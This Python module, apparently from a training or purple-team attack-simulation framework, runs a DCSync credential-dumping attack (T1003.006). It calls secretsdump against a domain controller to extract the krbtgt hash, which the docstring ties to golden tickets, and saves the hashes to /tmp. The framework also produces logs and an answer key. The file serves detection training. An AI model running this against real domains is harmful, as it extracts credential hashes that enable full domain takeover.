#!/usr/bin/env python3
# attack-sim/atomic-attacks/dcsync.py
"""
DCSync attack - T1003.006

Uses directory replication to extract password hashes from domain controller.
Requires DCSync rights (Replicating Directory Changes).
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


TECHNIQUE_ID = "T1003.006"
TECHNIQUE_NAME = "DCSync"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    target_user: str = "krbtgt",
    domain_admin_user: str = None,
    domain_admin_pass: str = None,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute DCSync attack.

    Args:
        target_user: User to extract (default: krbtgt for golden ticket)
        domain_admin_user: DA username (if None, uses config)
        domain_admin_pass: DA password (if None, uses config)
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    # Use provided creds or fall back to config
    if domain_admin_user and domain_admin_pass:
        username, password = domain_admin_user, domain_admin_pass
    else:
        # This attack requires elevated privileges - using service account as placeholder
        _, username, password = config.get_user_creds("esn.local", "service")

    target = f"{domain.name}/{username}:{password}@{domain.dc_ip}"
    args = [
        target,
        "-just-dc-user", target_user,
        "-outputfile", f"/tmp/dcsync_{target_user}.txt",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=TECHNIQUE_NAME,
        tool="secretsdump",
        args=args,
    )

    if result.success:
        output_callback(f"\n[+] DCSync complete for {target_user}!")
        output_callback(f"    Hashes saved to: /tmp/dcsync_{target_user}.txt")

    return result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--target-user", "-u", default="krbtgt", help="User to DCSync")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.target_user, dry_run=args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
